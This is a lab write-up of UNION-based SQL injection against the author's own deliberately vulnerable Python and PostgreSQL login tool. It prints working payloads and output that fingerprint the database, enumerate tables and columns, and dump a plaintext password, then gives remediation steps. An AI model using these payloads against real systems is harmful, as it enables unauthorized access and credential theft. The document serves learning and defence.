# UNION-Based SQL Injection in a Python & PostgreSQL CLI App

> **Author:** Huzaifa Mohammed   
> **Date:** 2026-11-23  
> **Category:** SQL Injection (UNION-Based) / Database Enumeration  
> **Environment:** Local Lab — Python (`psycopg2`) + PostgreSQL 19.0 (`localhost:5432`)  
> **Files:** `vulnerable_login.py` (exploited below) | `secure_login.py` (fixed version)

## 📌 Scenario

To practice PortSwigger's SQL Injection labs hands-on, I built a local CLI login app (`vulnerable_login.py`) from scratch using Python (`psycopg2`) and PostgreSQL. Because the `log_in()` function inserts user input directly into the SQL query using Python f-strings (`select * from users where name='{name}' and password = '{password}'`) and prints the raw returned rows, an attacker can bypass authentication and dump the database using `UNION`-based SQL Injection.

## 🔍 Step-by-Step Walkthrough

The vulnerable query returns **2 `text` columns** (`name`, `password`). Every payload below closes the `name` string with `'`, injects a 2-column `UNION SELECT`, and comments out the password check with `--` (any dummy value can be entered at the password prompt).

### 1. Fingerprint Database Version & Current Database

**Payload (`enter your name`):**
```sql
' UNION SELECT version(), current_database() --
```

**Output:**
```text
log in successful [('PostgreSQL 19.0 on x86_64-windows, compiled by msvc-19.44.35230, 64-bit', 'users')]
```

**Result:** Target runs **PostgreSQL 19.0 (64-bit, Windows)** on database `users`.

### 2. Identify Database User & Active Schema

**Payload (`enter your name`):**
```sql
' UNION SELECT current_user, current_schema() --
```

**Output:**
```text
log in successful [('postgres', 'public')]
```

**Result:** App connects as the `postgres` **superuser** on the `public` schema.

### 3. Enumerate Server Network Binding

PostgreSQL requires matching data types in `UNION SELECT`, so `inet_server_addr()` (`inet`) and `inet_server_port()` (`integer`) are cast to `text` with `::text`.

**Payload (`enter your name`):**
```sql
' UNION SELECT inet_server_addr()::text, inet_server_port()::text --
```

**Output:**
```text
log in successful [('::1/128', '5432')]
```

**Result:** PostgreSQL listens on IPv6 loopback (`::1/128`), port `5432`.

### 4. Enumerate Tables in the `public` Schema

**Payload (`OFFSET 0`):**
```sql
' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema = 'public' LIMIT 1 OFFSET 0 --
```

**Output:**
```text
log in successful [('users', 'public')]
```

**Payload (`OFFSET 1`):**
```sql
' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema = 'public' LIMIT 1 OFFSET 1 --
```

**Output:**
```text
username or password wrong []
```

**Result:** `users` is the only table in `public`.

### 5. Enumerate Columns in the `users` Table

**Payload (`OFFSET 0`):**
```sql
' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema = 'public' AND table_name = 'users' LIMIT 1 OFFSET 0 --
```

**Output:**
```text
log in successful [('name', 'text')]
```

**Payload (`OFFSET 1`):**
```sql
' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema = 'public' AND table_name = 'users' LIMIT 1 OFFSET 1 --
```

**Output:**
```text
log in successful [('password', 'text')]
```

**Result:** `users` has two `text` columns: `name` and `password`.

### 6. Extract User Credentials

**Payload (`OFFSET 0`):**
```sql
' UNION SELECT name, password FROM users LIMIT 1 OFFSET 0 --
```

**Output:**
```text
log in successful [('Ahmed', '0000')]
```

**Result:** Extracted user `Ahmed` and plaintext password `0000` without valid credentials.

## 📊 Extracted Data Summary

| Step | Target Information | Extracted Value |
| :--- | :--- | :--- |
| 1 | DBMS Version | `PostgreSQL 19.0 on x86_64-windows` |
| 1 | Current Database | `users` |
| 2 | Database User / Schema | `postgres` / `public` |
| 3 | Server Address / Port | `::1/128` / `5432` |
| 4 | Table Name | `users` |
| 5 | Columns (`type`) | `name` (`text`), `password` (`text`) |
| 6 | Dumped Credential | `Ahmed` : `0000` |

## 🛡️ Remediation (`secure_login.py`)

To fix the vulnerabilities identified in `vulnerable_login.py`, the hardened version (`secure_login.py`) applies four core controls:

- **Parameterized Queries:** Replace f-string SQL queries in both `log_in()` and `Sign_up()` with `%s` placeholders and tuple binding (`cur.execute("SELECT ... WHERE name = %s", (name,))`).
- **Password Hashing:** Hash user passwords with `bcrypt` or `argon2` instead of storing plaintext credentials.
- **Environment Variables (`.env`):** Remove hardcoded database credentials from source code and load them via environment variables (with `.env` excluded in `.gitignore`).
- **Least Privilege & Safe Output:** Connect with a restricted database role instead of the `postgres` superuser, and never print raw query rows or database error objects to the terminal.

## 💡 Key Takeaways

- **Parameterized queries are mandatory:** A single f-string in a SQL query turns a basic login prompt into full database extraction.
- **PostgreSQL `UNION` enforces strict types:** Casting non-text functions with `::text` (such as `inet_server_addr()::text`) is required when matching `text` columns.
- **Defense in depth multiplies protection:** SQL Injection was the entry point, while superuser privileges, plaintext passwords, and raw row output maximized the impact.
- **Building and breaking your own code proves mastery:** Pairing `vulnerable_login.py` with `secure_login.py` demonstrates both offensive exploitation and defensive engineering.